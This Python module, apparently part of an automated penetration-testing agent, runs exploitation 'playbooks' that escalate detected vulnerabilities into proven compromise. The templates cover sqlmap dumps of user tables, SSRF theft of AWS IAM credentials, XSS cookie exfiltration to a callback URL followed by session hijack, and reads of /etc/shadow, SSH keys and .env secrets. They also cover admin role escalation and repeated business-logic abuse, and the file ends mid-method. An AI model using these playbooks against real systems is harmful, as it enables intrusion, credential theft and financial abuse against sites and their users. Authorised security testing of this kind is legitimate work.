"""
Impact Prover — Transforms vulnerability detections into full proof-of-impact exploits.

The VEXT exploit chain requires progression through:
  SIGNAL_DETECTED -> CONFIRMED_EXPLOITABLE -> PAYLOAD_WORKING -> IMPACT_PROVEN -> FINDING_READY

This module automates the IMPACT_PROVEN stage by executing vulnerability-class-specific
playbooks that demonstrate real-world attacker impact (data extraction, privilege
escalation, credential theft, etc.) rather than just detection.

Key principle: "detection != exploitation" — a reflected parameter is not XSS,
a SQL error is not data extraction.  This module proves actual impact.
"""
from __future__ import annotations

import logging
import os
import re
import time
import traceback
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Callable, Dict, List, Optional, Tuple

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Configuration
# ---------------------------------------------------------------------------

MAX_PLAYBOOK_STEPS = int(os.getenv("IMPACT_PROVER_MAX_STEPS", "20"))
STEP_TIMEOUT_SEC = int(os.getenv("IMPACT_PROVER_STEP_TIMEOUT", "30"))
SCREENSHOT_ON_SUCCESS = os.getenv("IMPACT_PROVER_SCREENSHOT_ON_SUCCESS", "true").lower() in ("true", "1", "yes")
MAX_EVIDENCE_SIZE_BYTES = int(os.getenv("IMPACT_PROVER_MAX_EVIDENCE_BYTES", "65536"))


# ---------------------------------------------------------------------------
# Impact levels — ordered from weakest to strongest proof
# ---------------------------------------------------------------------------

class ImpactLevel(Enum):
    DETECTION = "DETECTION"
    CONFIRMED = "CONFIRMED"
    DATA_EXTRACTED = "DATA_EXTRACTED"
    FULL_COMPROMISE = "FULL_COMPROMISE"


IMPACT_LEVEL_RANK = {
    ImpactLevel.DETECTION: 0,
    ImpactLevel.CONFIRMED: 1,
    ImpactLevel.DATA_EXTRACTED: 2,
    ImpactLevel.FULL_COMPROMISE: 3,
}


# ---------------------------------------------------------------------------
# Data classes
# ---------------------------------------------------------------------------

@dataclass
class EvidenceItem:
    """A single piece of evidence collected during impact proving."""
    evidence_type: str  # screenshot, request_response, extracted_data, command_output
    description: str
    content: str
    timestamp: float = field(default_factory=time.time)

    def truncated_content(self, max_bytes: int = MAX_EVIDENCE_SIZE_BYTES) -> str:
        """Return content truncated to max_bytes to avoid memory issues."""
        if len(self.content) <= max_bytes:
            return self.content
        return self.content[:max_bytes] + f"\n... [truncated at {max_bytes} bytes]"


@dataclass
class PlaybookStep:
    """A single step in an impact proving playbook."""
    description: str
    action_type: str  # browser, cli, script
    template: str  # command/script template with {placeholders}
    success_indicators: List[str] = field(default_factory=list)  # regex patterns
    screenshot: bool = False
    optional: bool = False  # if True, failure does not abort playbook
    timeout_sec: int = STEP_TIMEOUT_SEC


@dataclass
class ImpactPlaybook:
    """A sequence of steps to prove impact for a specific vulnerability class."""
    vuln_class: str
    steps: List[PlaybookStep]
    expected_impact: str
    severity_multiplier: float  # how much this proves impact (e.g., 10x for data extraction)
    min_impact_level: ImpactLevel = ImpactLevel.CONFIRMED
    max_impact_level: ImpactLevel = ImpactLevel.FULL_COMPROMISE

    def __post_init__(self):
        if self.severity_multiplier < 0:
            raise ValueError(f"severity_multiplier must be non-negative, got {self.severity_multiplier}")
        if not self.steps:
            raise ValueError(f"Playbook for {self.vuln_class} must have at least one step")


@dataclass
class ImpactProof:
    """The result of running an impact playbook against a finding."""
    vuln_class: str
    impact_level: str  # DETECTION, CONFIRMED, DATA_EXTRACTED, FULL_COMPROMISE
    evidence: List[EvidenceItem] = field(default_factory=list)
    reproduction_steps: List[str] = field(default_factory=list)
    severity_estimate: str = "MEDIUM"  # CRITICAL, HIGH, MEDIUM, LOW
    playbook_used: Optional[str] = None
    steps_completed: int = 0
    steps_total: int = 0
    error: Optional[str] = None
    started_at: float = field(default_factory=time.time)
    completed_at: Optional[float] = None
    duration_sec: float = 0.0

    def finalize(self):
        """Set completion timestamp and duration."""
        self.completed_at = time.time()
        self.duration_sec = self.completed_at - self.started_at

    def add_evidence(self, item: EvidenceItem):
        """Add evidence item with size check."""
        if len(item.content) > MAX_EVIDENCE_SIZE_BYTES:
            item.content = item.truncated_content()
        self.evidence.append(item)


# ---------------------------------------------------------------------------
# Step execution result
# ---------------------------------------------------------------------------

@dataclass
class StepResult:
    """Result of executing a single playbook step."""
    success: bool
    output: str = ""
    evidence: Optional[EvidenceItem] = None
    screenshot_data: Optional[str] = None
    error: Optional[str] = None


# ---------------------------------------------------------------------------
# Built-in playbooks
# ---------------------------------------------------------------------------

def _build_sqli_playbook() -> ImpactPlaybook:
    """SQL Injection — detect backend, extract data via UNION/blind, dump users."""
    return ImpactPlaybook(
        vuln_class="SQLI",
        expected_impact="Database contents extracted including user credentials",
        severity_multiplier=10.0,
        min_impact_level=ImpactLevel.CONFIRMED,
        max_impact_level=ImpactLevel.FULL_COMPROMISE,
        steps=[
            PlaybookStep(
                description="Detect database backend type via error-based fingerprinting",
                action_type="cli",
                template=(
                    "sqlmap -u '{target_url}' --batch --level=1 --risk=1 "
                    "--fingerprint --no-logging --output-dir=/tmp/sqlmap_{run_id}"
                ),
                success_indicators=[
                    r"back-end DBMS:\s+\w+",
                    r"Type:\s+(MySQL|PostgreSQL|MSSQL|Oracle|SQLite)",
                ],
                screenshot=False,
            ),
            PlaybookStep(
                description="Enumerate databases using detected injection point",
                action_type="cli",
                template=(
                    "sqlmap -u '{target_url}' --batch --level=2 --risk=1 "
                    "--dbs --no-logging --output-dir=/tmp/sqlmap_{run_id}"
                ),
                success_indicators=[
                    r"available databases",
                    r"\[\*\]\s+\w+",
                ],
                screenshot=False,
            ),
            PlaybookStep(
                description="Extract table names from target database",
                action_type="cli",
                template=(
                    "sqlmap -u '{target_url}' --batch --level=2 --risk=1 "
                    "-D '{database}' --tables --no-logging --output-dir=/tmp/sqlmap_{run_id}"
                ),
                success_indicators=[
                    r"Database:\s+\w+",
                    r"\|\s+\w+\s+\|",
                ],
                screenshot=False,
                optional=True,
            ),
            PlaybookStep(
                description="Dump user table to prove data extraction (limited to 3 rows)",
                action_type="cli",
                template=(
                    "sqlmap -u '{target_url}' --batch --level=2 --risk=1 "
                    "-D '{database}' -T '{table}' --dump --stop=3 "
                    "--no-logging --output-dir=/tmp/sqlmap_{run_id}"
                ),
                success_indicators=[
                    r"Table:\s+\w+",
                    r"dumped to",
                    r"\|\s+.+\s+\|",
                ],
                screenshot=False,
            ),
        ],
    )


def _build_ssrf_playbook() -> ImpactPlaybook:
    """SSRF — access cloud metadata, extract credentials, enumerate services."""
    return ImpactPlaybook(
        vuln_class="SSRF",
        expected_impact="Cloud instance metadata and IAM credentials extracted",
        severity_multiplier=8.0,
        min_impact_level=ImpactLevel.CONFIRMED,
        max_impact_level=ImpactLevel.FULL_COMPROMISE,
        steps=[
            PlaybookStep(
                description="Probe cloud metadata endpoint via SSRF vector",
                action_type="browser",
                template=(
                    "Navigate to {vulnerable_url} and inject "
                    "http://169.254.169.254/latest/meta-data/ as the SSRF payload"
                ),
                success_indicators=[
                    r"ami-id",
                    r"instance-id",
                    r"hostname",
                    r"iam",
                ],
                screenshot=True,
            ),
            PlaybookStep(
                description="Retrieve IAM role name from metadata",
                action_type="browser",
                template=(
                    "Navigate to {vulnerable_url} and inject "
                    "http://169.254.169.254/latest/meta-data/iam/security-credentials/ "
                    "as the SSRF payload"
                ),
                success_indicators=[
                    r"[A-Za-z]+-[A-Za-z]+",  # IAM role name pattern
                ],
                screenshot=True,
            ),
            PlaybookStep(
                description="Extract temporary IAM credentials from metadata",
                action_type="browser",
                template=(
                    "Navigate to {vulnerable_url} and inject "
                    "http://169.254.169.254/latest/meta-data/iam/security-credentials/{iam_role} "
                    "as the SSRF payload"
                ),
                success_indicators=[
                    r"AccessKeyId",
                    r"SecretAccessKey",
                    r"Token",
                ],
                screenshot=True,
            ),
            PlaybookStep(
                description="Enumerate internal services via SSRF to common ports",
                action_type="cli",
                template=(
                    "for port in 80 443 8080 8443 3000 5000 6379 27017; do "
                    "curl -s -o /dev/null -w '%{{http_code}} port:$port\\n' "
                    "'{vulnerable_url_with_payload}http://127.0.0.1:$port/' "
                    "--max-time 3; done"
                ),
                success_indicators=[
                    r"200\s+port:\d+",
                    r"30[12]\s+port:\d+",
                ],
                screenshot=False,
                optional=True,
            ),
        ],
    )


def _build_idor_playbook() -> ImpactPlaybook:
    """IDOR — enumerate object IDs, access other users' data."""
    return ImpactPlaybook(
        vuln_class="IDOR",
        expected_impact="Cross-user data access demonstrated via object ID manipulation",
        severity_multiplier=6.0,
        min_impact_level=ImpactLevel.CONFIRMED,
        max_impact_level=ImpactLevel.DATA_EXTRACTED,
        steps=[
            PlaybookStep(
                description="Access the original resource with authenticated session",
                action_type="browser",
                template="Navigate to {resource_url} and capture the response body",
                success_indicators=[
                    r"\"id\"",
                    r"\"user",
                    r"200",
                ],
                screenshot=True,
            ),
            PlaybookStep(
                description="Enumerate adjacent object IDs to find another user's resource",
                action_type="cli",
                template=(
                    "for id in $(seq {start_id} {end_id}); do "
                    "curl -s -H 'Cookie: {session_cookie}' "
                    "'{base_url}/{resource_path}/'$id "
                    "-w '\\nHTTP_CODE:%{{http_code}}\\n' --max-time 5; done"
                ),
                success_indicators=[
                    r"HTTP_CODE:200",
                ],
                screenshot=False,
            ),
            PlaybookStep(
                description="Access another user's resource to prove cross-user data leak",
                action_type="browser",
                template=(
                    "Navigate to {base_url}/{resource_path}/{other_user_id} "
                    "with the current session and capture the response"
                ),
                success_indicators=[
                    r"\"(email|username|name)\"",
                    r"\"id\"\s*:\s*{other_user_id}",
                ],
                screenshot=True,
            ),
            PlaybookStep(
                description="Compare original and target responses to confirm data belongs to different user",
                action_type="script",
                template=(
                    "Compare the user identifiers in the two responses. "
                    "Original user: {original_user_id}, Target: {other_user_id}. "
                    "Verify the returned data contains the target user's information, "
                    "not our own."
                ),
                success_indicators=[
                    r"different\s+user",
                    r"confirmed",
                ],
                screenshot=False,
            ),
        ],
    )


def _build_xss_playbook() -> ImpactPlaybook:
    """XSS — inject payload, capture cookies, demonstrate session hijack."""
    return ImpactPlaybook(
        vuln_class="XSS",
        expected_impact="Session cookies captured via injected JavaScript",
        severity_multiplier=5.0,
        min_impact_level=ImpactLevel.CONFIRMED,
        max_impact_level=ImpactLevel.DATA_EXTRACTED,
        steps=[
            PlaybookStep(
                description="Inject XSS payload that captures document.cookie",
                action_type="browser",
                template=(
                    "Navigate to {vulnerable_url} and inject the payload: "
                    "<script>fetch('{callback_url}?c='+document.cookie)</script> "
                    "via the {injection_parameter} parameter"
                ),
                success_indicators=[
                    r"<script>",
                    r"fetch\(",
                    r"document\.cookie",
                ],
                screenshot=True,
            ),
            PlaybookStep(
                description="Verify payload execution by checking for cookie exfiltration",
                action_type="browser",
                template=(
                    "Open browser devtools Network tab and verify the outbound "
                    "request to {callback_url} contains cookie data"
                ),
                success_indicators=[
                    r"session",
                    r"cookie",
                    r"token",
                ],
                screenshot=True,
            ),
            PlaybookStep(
                description="Demonstrate session hijack by using stolen cookie in new context",
                action_type="cli",
                template=(
                    "curl -s -H 'Cookie: {stolen_cookie}' "
                    "'{target_url}/api/me' --max-time 10"
                ),
                success_indicators=[
                    r"\"(user|email|username)\"",
                    r"200",
                ],
                screenshot=False,
                optional=True,
            ),
            PlaybookStep(
                description="Generate self-contained XSS proof-of-concept URL",
                action_type="script",
                template=(
                    "Construct a URL that, when visited by a victim, "
                    "will execute JavaScript in their browser context: "
                    "{base_url}{vulnerable_path}?{injection_parameter}="
                    "<script>alert(document.domain)</script>"
                ),
                success_indicators=[
                    r"alert\(",
                    r"document\.domain",
                ],
                screenshot=True,
            ),
        ],
    )


def _build_auth_bypass_playbook() -> ImpactPlaybook:
    """Auth Bypass — access admin panel, escalate privileges."""
    return ImpactPlaybook(
        vuln_class="AUTH_BYPASS",
        expected_impact="Administrative access obtained without valid credentials",
        severity_multiplier=10.0,
        min_impact_level=ImpactLevel.CONFIRMED,
        max_impact_level=ImpactLevel.FULL_COMPROMISE,
        steps=[
            PlaybookStep(
                description="Capture baseline response as unprivileged user",
                action_type="browser",
                template=(
                    "Navigate to {admin_url} with no authentication and "
                    "capture the response (expected: 401/403)"
                ),
                success_indicators=[
                    r"(401|403|Unauthorized|Forbidden)",
                ],
                screenshot=True,
            ),
            PlaybookStep(
                description="Apply authentication bypass technique",
                action_type="browser",
                template=(
                    "Navigate to {admin_url} using the bypass method: {bypass_technique}. "
                    "Common techniques: header injection (X-Forwarded-For: 127.0.0.1), "
                    "path traversal (/admin/../admin), HTTP verb tampering, "
                    "JWT manipulation ({jwt_payload})"
                ),
                success_indicators=[
                    r"(200|admin|dashboard|panel|settings)",
                ],
                screenshot=True,
            ),
            PlaybookStep(
                description="Verify elevated access by accessing admin-only functionality",
                action_type="browser",
                template=(
                    "Navigate to {admin_url}/users or {admin_url}/settings "
                    "and verify access to admin-only data"
                ),
                success_indicators=[
                    r"(users|settings|config|admin)",
                    r"200",
                ],
                screenshot=True,
            ),
            PlaybookStep(
                description="Attempt privilege escalation by modifying user roles",
                action_type="cli",
                template=(
                    "curl -s -X {http_method} '{admin_url}/api/users/{target_user}' "
                    "-H 'Content-Type: application/json' "
                    "-H '{bypass_header}' "
                    "-d '{{\"role\": \"admin\"}}' --max-time 10"
                ),
                success_indicators=[
                    r"(200|success|updated|admin)",
                ],
                screenshot=False,
                optional=True,
            ),
        ],
    )


def _build_file_read_playbook() -> ImpactPlaybook:
    """File Read / Path Traversal / LFI — read sensitive files, escalate."""
    return ImpactPlaybook(
        vuln_class="FILE_READ",
        expected_impact="Sensitive server-side files extracted including credentials",
        severity_multiplier=7.0,
        min_impact_level=ImpactLevel.CONFIRMED,
        max_impact_level=ImpactLevel.FULL_COMPROMISE,
        steps=[
            PlaybookStep(
                description="Read /etc/passwd to confirm arbitrary file read",
                action_type="cli",
                template=(
                    "curl -s '{vulnerable_url}{traversal_prefix}/etc/passwd' "
                    "--max-time 10"
                ),
                success_indicators=[
                    r"root:.*:0:0:",
                    r"/bin/(bash|sh)",
                    r"nobody:",
                ],
                screenshot=False,
            ),
            PlaybookStep(
                description="Read application configuration files for credentials",
                action_type="cli",
                template=(
                    "for f in .env config.php wp-config.php application.yml "
                    "settings.py database.yml .git/config; do "
                    "echo '=== '$f' ===' && "
                    "curl -s '{vulnerable_url}{traversal_prefix}/{app_root}/'$f "
                    "--max-time 5; done"
                ),
                success_indicators=[
                    r"(DB_PASSWORD|DATABASE_URL|SECRET_KEY|API_KEY|password)",
                    r"(mysql|postgres|mongodb)://",
                ],
                screenshot=False,
            ),
            PlaybookStep(
                description="Attempt to read SSH keys or other credential files",
                action_type="cli",
                template=(
                    "for f in /root/.ssh/id_rsa /home/{username}/.ssh/id_rsa "
                    "/proc/self/environ /etc/shadow; do "
                    "echo '=== '$f' ===' && "
                    "curl -s '{vulnerable_url}{traversal_prefix}'$f "
                    "--max-time 5; done"
                ),
                success_indicators=[
                    r"BEGIN.*PRIVATE KEY",
                    r"PRIVATE KEY",
                    r"root:\$",
                ],
                screenshot=False,
                optional=True,
            ),
            PlaybookStep(
                description="Check for RCE upgrade via log poisoning or proc/self/fd",
                action_type="cli",
                template=(
                    "curl -s '{vulnerable_url}{traversal_prefix}/proc/self/cmdline' "
                    "--max-time 5 | tr '\\0' ' '"
                ),
                success_indicators=[
                    r"(python|node|java|php|ruby|apache|nginx)",
                ],
                screenshot=False,
                optional=True,
            ),
        ],
    )


def _build_rce_playbook() -> ImpactPlaybook:
    """RCE — execute commands, prove access, demonstrate filesystem control."""
    return ImpactPlaybook(
        vuln_class="RCE",
        expected_impact="Arbitrary command execution on remote server",
        severity_multiplier=10.0,
        min_impact_level=ImpactLevel.CONFIRMED,
        max_impact_level=ImpactLevel.FULL_COMPROMISE,
        steps=[
            PlaybookStep(
                description="Execute 'id' or 'whoami' to confirm command execution",
                action_type="cli",
                template=(
                    "curl -s '{vulnerable_url}' {rce_payload_id} --max-time 10"
                ),
                success_indicators=[
                    r"uid=\d+",
                    r"(root|www-data|node|app)",
                ],
                screenshot=False,
            ),
            PlaybookStep(
                description="Read system information to prove server access",
                action_type="cli",
                template=(
                    "curl -s '{vulnerable_url}' {rce_payload_uname} --max-time 10"
                ),
                success_indicators=[
                    r"Linux",
                    r"x86_64|aarch64",
                    r"Darwin",
                ],
                screenshot=False,
            ),
            PlaybookStep(
                description="List directory contents of application root",
                action_type="cli",
                template=(
                    "curl -s '{vulnerable_url}' {rce_payload_ls} --max-time 10"
                ),
                success_indicators=[
                    r"(index\.|app\.|server\.|manage\.|package\.json|Gemfile)",
                    r"total\s+\d+",
                ],
                screenshot=False,
            ),
            PlaybookStep(
                description="Read /etc/passwd to demonstrate filesystem access",
                action_type="cli",
                template=(
                    "curl -s '{vulnerable_url}' {rce_payload_cat_passwd} --max-time 10"
                ),
                success_indicators=[
                    r"root:.*:0:0:",
                ],
                screenshot=False,
            ),
            PlaybookStep(
                description="Check for container/cloud environment indicators",
                action_type="cli",
                template=(
                    "curl -s '{vulnerable_url}' {rce_payload_env} --max-time 10"
                ),
                success_indicators=[
                    r"(AWS_|KUBERNETES_|DOCKER_|ECS_|DATABASE_URL|SECRET)",
                ],
                screenshot=False,
                optional=True,
            ),
        ],
    )


def _build_business_logic_playbook() -> ImpactPlaybook:
    """Business Logic — automate abuse, demonstrate financial/operational impact."""
    return ImpactPlaybook(
        vuln_class="BUSINESS_LOGIC",
        expected_impact="Business logic flaw exploited to cause financial or operational damage",
        severity_multiplier=5.0,
        min_impact_level=ImpactLevel.CONFIRMED,
        max_impact_level=ImpactLevel.DATA_EXTRACTED,
        steps=[
            PlaybookStep(
                description="Capture baseline state (account balance, inventory, etc.)",
                action_type="browser",
                template=(
                    "Navigate to {state_url} and record the current value of "
                    "{business_metric} (e.g., balance, credits, inventory count)"
                ),
                success_indicators=[
                    r"\d+",
                    r"(balance|credits|inventory|points|count)",
                ],
                screenshot=True,
            ),
            PlaybookStep(
                description="Execute first iteration of business logic abuse",
                action_type="browser",
                template=(
                    "Perform the abuse action: {abuse_action}. "
                    "For example: apply coupon multiple times, exploit race condition "
                    "in payment, manipulate quantity to negative, bypass rate limit"
                ),
                success_indicators=[
                    r"(success|confirmed|applied|processed)",
                ],
                screenshot=True,
            ),
            PlaybookStep(
                description="Repeat abuse action to demonstrate scalability",
                action_type="cli",
                template=(
                    "for i in $(seq 1 {iteration_count}); do "
                    "curl -s -X POST '{abuse_endpoint}' "
                    "-H 'Cookie: {session_cookie}' "
                    "-H 'Content-Type: application/json' "
                    "-d '{abuse_payload}' --max-time 5; "
                    "echo \" iteration:$i\"; done"
                ),
                success_indicators=[
                    r"(success|200|confirmed)",
                    r"iteration:\d+",
                ],
                screenshot=False,
            ),
            PlaybookStep(
                description="Capture post-abuse state to quantify impact",
                action_type="browser",
                template=(
                    "Navigate to {state_url} and record the new value of "
                    "{business_metric}. Compare with baseline to quantify "
                    "financial impact."
                ),
                success_indicators=[
                    r"\d+",
                ],
                screenshot=True,
            ),
        ],
    )


# ---------------------------------------------------------------------------
# Playbook registry
# ---------------------------------------------------------------------------

_PLAYBOOK_BUILDERS: Dict[str, Callable[[], ImpactPlaybook]] = {
    "SQLI": _build_sqli_playbook,
    "SQL_INJECTION": _build_sqli_playbook,
    "SSRF": _build_ssrf_playbook,
    "IDOR": _build_idor_playbook,
    "INSECURE_DIRECT_OBJECT_REFERENCE": _build_idor_playbook,
    "XSS": _build_xss_playbook,
    "CROSS_SITE_SCRIPTING": _build_xss_playbook,
    "XSS_STORED": _build_xss_playbook,
    "XSS_REFLECTED": _build_xss_playbook,
    "AUTH_BYPASS": _build_auth_bypass_playbook,
    "AUTHENTICATION_BYPASS": _build_auth_bypass_playbook,
    "MFA_BYPASS": _build_auth_bypass_playbook,
    "FILE_READ": _build_file_read_playbook,
    "PATH_TRAVERSAL": _build_file_read_playbook,
    "LFI": _build_file_read_playbook,
    "LOCAL_FILE_INCLUSION": _build_file_read_playbook,
    "RCE": _build_rce_playbook,
    "REMOTE_CODE_EXECUTION": _build_rce_playbook,
    "COMMAND_INJECTION": _build_rce_playbook,
    "SSTI": _build_rce_playbook,
    "BUSINESS_LOGIC": _build_business_logic_playbook,
    "BUSINESS_LOGIC_ABUSE": _build_business_logic_playbook,
    "RACE_CONDITION": _build_business_logic_playbook,
}

# Severity estimation based on impact level + vuln class
_SEVERITY_MAP: Dict[str, Dict[str, str]] = {
    "SQLI": {
        "DETECTION": "HIGH",
        "CONFIRMED": "HIGH",
        "DATA_EXTRACTED": "CRITICAL",
        "FULL_COMPROMISE": "CRITICAL",
    },
    "SSRF": {
        "DETECTION": "MEDIUM",
        "CONFIRMED": "HIGH",
        "DATA_EXTRACTED": "CRITICAL",
        "FULL_COMPROMISE": "CRITICAL",
    },
    "IDOR": {
        "DETECTION": "MEDIUM",
        "CONFIRMED": "HIGH",
        "DATA_EXTRACTED": "HIGH",
        "FULL_COMPROMISE": "CRITICAL",
    },
    "XSS": {
        "DETECTION": "LOW",
        "CONFIRMED": "MEDIUM",
        "DATA_EXTRACTED": "HIGH",
        "FULL_COMPROMISE": "HIGH",
    },
    "AUTH_BYPASS": {
        "DETECTION": "HIGH",
        "CONFIRMED": "CRITICAL",
        "DATA_EXTRACTED": "CRITICAL",
        "FULL_COMPROMISE": "CRITICAL",
    },
    "FILE_READ": {
        "DETECTION": "MEDIUM",
        "CONFIRMED": "HIGH",
        "DATA_EXTRACTED": "HIGH",
        "FULL_COMPROMISE": "CRITICAL",
    },
    "RCE": {
        "DETECTION": "HIGH",
        "CONFIRMED": "CRITICAL",
        "DATA_EXTRACTED": "CRITICAL",
        "FULL_COMPROMISE": "CRITICAL",
    },
    "BUSINESS_LOGIC": {
        "DETECTION": "LOW",
        "CONFIRMED": "MEDIUM",
        "DATA_EXTRACTED": "HIGH",
        "FULL_COMPROMISE": "HIGH",
    },
}


def _normalize_vuln_class(vuln_class: str) -> str:
    """Normalize vulnerability class name to match playbook registry keys."""
    normalized = vuln_class.upper().strip().replace("-", "_").replace(" ", "_")
    # Common aliases
    aliases = {
        "SQL_INJECTION": "SQLI",
        "INSECURE_DIRECT_OBJECT_REFERENCE": "IDOR",
        "CROSS_SITE_SCRIPTING": "XSS",
        "AUTHENTICATION_BYPASS": "AUTH_BYPASS",
        "MFA_BYPASS": "AUTH_BYPASS",
        "PATH_TRAVERSAL": "FILE_READ",
        "LFI": "FILE_READ",
        "LOCAL_FILE_INCLUSION": "FILE_READ",
        "REMOTE_CODE_EXECUTION": "RCE",
        "COMMAND_INJECTION": "RCE",
        "SSTI": "RCE",
        "BUSINESS_LOGIC_ABUSE": "BUSINESS_LOGIC",
        "RACE_CONDITION": "BUSINESS_LOGIC",
        "XSS_STORED": "XSS",
        "XSS_REFLECTED": "XSS",
    }
    return aliases.get(normalized, normalized)


def _estimate_severity(vuln_class: str, impact_level: str) -> str:
    """Estimate finding severity based on vuln class and proven impact level."""
    canonical = _normalize_vuln_class(vuln_class)
    class_map = _SEVERITY_MAP.get(canonical, {})
    return class_map.get(impact_level, "MEDIUM")


# ---------------------------------------------------------------------------
# ImpactProver
# ---------------------------------------------------------------------------

class ImpactProver:
    """
    Orchestrates proof-of-impact exploitation for detected vulnerabilities.

    Takes a finding (with detection evidence) and runs a vulnerability-class-specific
    playbook to escalate from DETECTION to CONFIRMED / DATA_EXTRACTED / FULL_COMPROMISE.
    """

    def __init__(self, run_id: str, agent_id: str):
        self.run_id = run_id
        self.agent_id = agent_id
        self._playbook_cache: Dict[str, ImpactPlaybook] = {}
        self._proof_history: List[ImpactProof] = []
        logger.info(
            "ImpactProver initialized for run=%s agent=%s",
            run_id, agent_id,
        )

    # ------------------------------------------------------------------
    # Playbook access
    # ------------------------------------------------------------------

    def get_playbook(self, vuln_class: str) -> Optional[ImpactPlaybook]:
        """
        Return the exploitation playbook for a given vulnerability class.

        Returns None if no playbook is registered for the class.
        """
        normalized = vuln_class.upper().strip().replace("-", "_").replace(" ", "_")

        # Check cache first
        if normalized in self._playbook_cache:
            return self._playbook_cache[normalized]

        builder = _PLAYBOOK_BUILDERS.get(normalized)
        if builder is None:
            logger.warning(
                "No impact playbook registered for vuln_class=%s (normalized=%s)",
                vuln_class, normalized,
            )
            return None

        playbook = builder()
        self._playbook_cache[normalized] = playbook
        logger.info(
            "Loaded playbook for %s: %d steps, expected_impact=%s, severity_multiplier=%.1f",
            playbook.vuln_class, len(playbook.steps),
            playbook.expected_impact, playbook.severity_multiplier,
        )
        return playbook

    # ------------------------------------------------------------------
    # Core proving logic
    # ------------------------------------------------------------------

    async def prove_impact(
        self,
        finding: Dict[str, Any],
        browser_context: Any = None,
        cli_executor: Any = None,
    ) -> ImpactProof:
        """
        Orchestrate impact proof for a finding.

        Runs the appropriate playbook step-by-step, collecting evidence at each
        stage. Stops early if a required step fails.

        Args:
            finding: Dict with at least 'finding_type' or 'vuln_class', 'title',
                     and any relevant context (URLs, parameters, etc.)
            browser_context: Optional Playwright browser context for browser steps.
            cli_executor: Optional CLI executor for command steps (must have
                          an async `execute(cmd: str, timeout: int) -> str` method).

        Returns:
            ImpactProof with collected evidence and final impact level.
        """
        vuln_class = finding.get("vuln_class") or finding.get("finding_type", "UNKNOWN")
        canonical = _normalize_vuln_class(vuln_class)

        proof = ImpactProof(
            vuln_class=canonical,
            impact_level=ImpactLevel.DETECTION.value,
            playbook_used=canonical,
        )

        playbook = self.get_playbook(vuln_class)
        if playbook is None:
            proof.error = f"No playbook available for vuln_class={vuln_class}"
            proof.severity_estimate = _estimate_severity(canonical, proof.impact_level)
            proof.finalize()
            self._proof_history.append(proof)
            logger.warning("Impact proving skipped: %s", proof.error)
            return proof

        proof.steps_total = len(playbook.steps)
        highest_impact = ImpactLevel.DETECTION

        logger.info(
            "Starting impact proof for %s (%d steps) on run=%s",
            canonical, len(playbook.steps), self.run_id,
        )

        for step_idx, step in enumerate(playbook.steps):
            if step_idx >= MAX_PLAYBOOK_STEPS:
                logger.warning("Reached max playbook steps (%d), stopping", MAX_PLAYBOOK_STEPS)
                break

            logger.info(
                "Executing step %d/%d: %s [action_type=%s]",
                step_idx + 1, len(playbook.steps), step.description, step.action_type,
            )

            try:
                result = await self._execute_step(
                    step, finding, browser_context, cli_executor,
                )
            except Exception as exc:
                logger.error(
                    "Step %d failed with exception: %s", step_idx + 1, exc,
                )
                result = StepResult(
                    success=False,
                    error=f"Exception: {exc}",
                )

            # Record reproduction step regardless of outcome
            proof.reproduction_steps.append(
                f"Step {step_idx + 1}: {step.description} "
                f"[{'SUCCESS' if result.success else 'FAILED'}]"
            )

            if result.evidence:
                proof.add_evidence(result.evidence)

            if result.screenshot_data:
                proof.add_evidence(EvidenceItem(
                    evidence_type="screenshot",
                    description=f"Screenshot after step {step_idx + 1}: {step.description}",
                    content=result.screenshot_data,
                ))

            if result.success:
                proof.steps_completed += 1
                # Advance impact level based on progress through playbook
                new_level = self._compute_impact_level(
                    step_idx, len(playbook.steps), playbook,
                )
                if IMPACT_LEVEL_RANK.get(new_level, 0) > IMPACT_LEVEL_RANK.get(highest_impact, 0):
                    highest_impact = new_level
                    logger.info("Impact level advanced to %s", highest_impact.value)
            else:
                if not step.optional:
                    logger.warning(
                        "Required step %d failed, stopping playbook. Error: %s",
                        step_idx + 1, result.error,
                    )
                    proof.add_evidence(EvidenceItem(
                        evidence_type="command_output",
                        description=f"Failure at step {step_idx + 1}: {step.description}",
                        content=result.error or result.output or "No output",
                    ))
                    break
                else:
                    logger.info(
                        "Optional step %d failed, continuing. Error: %s",
                        step_idx + 1, result.error,
                    )

        proof.impact_level = highest_impact.value
        proof.severity_estimate = _estimate_severity(canonical, proof.impact_level)
        proof.finalize()
        self._proof_history.append(proof)

        logger.info(
            "Impact proof complete for %s: level=%s severity=%s steps=%d/%d duration=%.1fs",
            canonical, proof.impact_level, proof.severity_estimate,
            proof.steps_completed, proof.steps_total, proof.duration_sec,
        )

        return proof

    # ------------------------------------------------------------------
    # Step execution
    # ------------------------------------------------------------------

    async def _execute_step(
        self,
        step: PlaybookStep,
        finding: Dict[str, Any],
        browser_context: Any,
        cli_executor: Any,
    ) -> StepResult:
        """
        Execute a single playbook step, dispatching to browser or CLI.

        Template placeholders are filled from the finding dict. Missing
        placeholders are replaced with empty strings and logged as warnings.
        """
        # Render template with finding context
        rendered = self._render_template(step.template, finding)

        if step.action_type == "browser":
            return await self._execute_browser_step(
                step, rendered, browser_context,
            )
        elif step.action_type == "cli":
            return await self._execute_cli_step(
                step, rendered, cli_executor,
            )
        elif step.action_type == "script":
            return self._execute_script_step(step, rendered, finding)
        else:
            return StepResult(
                success=False,
                error=f"Unknown action_type: {step.action_type}",
            )

    async def _execute_browser_step(
        self,
        step: PlaybookStep,
        rendered_action: str,
        browser_context: Any,
    ) -> StepResult:
        """Execute a browser-based playbook step."""
        if browser_context is None:
            return StepResult(
                success=False,
                error="No browser_context provided for browser step",
            )

        try:
            # Browser context is expected to have navigate/evaluate methods
            # compatible with Playwright's BrowserContext or our browser_loop wrapper
            page = None
            if hasattr(browser_context, "pages") and browser_context.pages:
                page = browser_context.pages[0]
            elif hasattr(browser_context, "new_page"):
                page = await browser_context.new_page()

            if page is None:
                return StepResult(
                    success=False,
                    error="Could not obtain a page from browser_context",
                )

            # Extract URL from rendered action if present
            url_match = re.search(r'https?://\S+', rendered_action)
            output = ""
            if url_match:
                target_url = url_match.group(0).rstrip("'\")")
                try:
                    response = await page.goto(target_url, timeout=step.timeout_sec * 1000)
                    status = response.status if response else "no_response"
                    output = f"HTTP {status}\n"
                    body = await page.content()
                    output += body[:MAX_EVIDENCE_SIZE_BYTES]
                except Exception as nav_err:
                    output = f"Navigation error: {nav_err}"

            # Check success indicators
            success = self._check_success_indicators(output, step.success_indicators)

            # Capture screenshot if requested
            screenshot_data = None
